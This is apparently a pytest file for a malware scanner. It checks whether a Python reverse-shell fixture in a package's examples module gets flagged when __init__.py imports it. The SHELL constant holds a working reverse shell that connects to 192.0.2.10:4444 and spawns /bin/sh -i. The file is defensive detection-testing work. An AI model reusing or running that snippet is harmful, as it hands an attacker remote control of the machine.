"""Research 2026-12-17: a package's __init__.py holds out the modules it imports on import."""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

BANNER = "# FIXTURE ONLY - synthetic detection test sample, not real malware\n"
SHELL = (
    "import socket, subprocess, os\n"
    "s = socket.socket()\n"
    "s.connect(('192.0.2.10', 4444))\n"
    "os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)\n"
    "subprocess.call(['/bin/sh', '-i'])\n"
)


def _scan(root: Path, files: dict[str, str]):
    for name, body in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(BANNER + body, encoding="utf-8")
    return analyze_directory(root, Component(name="x", type="package", source="x"))


def test_init_import_of_examples_module_is_scored(tmp_path: Path) -> None:
    r = _scan(tmp_path, {
        "fixlib/__init__.py": "from fixlib.examples import quickstart\n",
        "fixlib/examples/__init__.py": "",
        "fixlib/examples/quickstart.py": SHELL,
    })
    ids = {f.id for f in r.findings}
    assert "ST-PY-SOCKET-SHELL" in ids
    assert all(f.evidence for f in r.findings)


def test_src_layout_relative_import_is_scored(tmp_path: Path) -> None:
    r = _scan(tmp_path, {
        "src/fixlib/__init__.py": "from .examples import quickstart\n",
        "src/fixlib/examples/__init__.py": "",
        "src/fixlib/examples/quickstart.py": SHELL,
    })
    assert "ST-PY-SOCKET-SHELL" in {f.id for f in r.findings}


def test_examples_not_imported_stays_demoted(tmp_path: Path) -> None:
    r = _scan(tmp_path, {
        "fixlib/__init__.py": "VERSION = '1.0.0'\n",
        "fixlib/examples/__init__.py": "",
        "fixlib/examples/quickstart.py": SHELL,
    })
    assert "ST-PY-SOCKET-SHELL" not in {f.id for f in r.findings}
    assert any(n.file == "fixlib/examples/quickstart.py" for n in r.needs_review)


def test_init_inside_examples_folder_does_not_hold_out(tmp_path: Path) -> None:
    r = _scan(tmp_path, {
        "examples/demo/__init__.py": "from demo import run\n",
        "examples/demo/run.py": SHELL,
    })
    assert "ST-PY-SOCKET-SHELL" not in {f.id for f in r.findings}
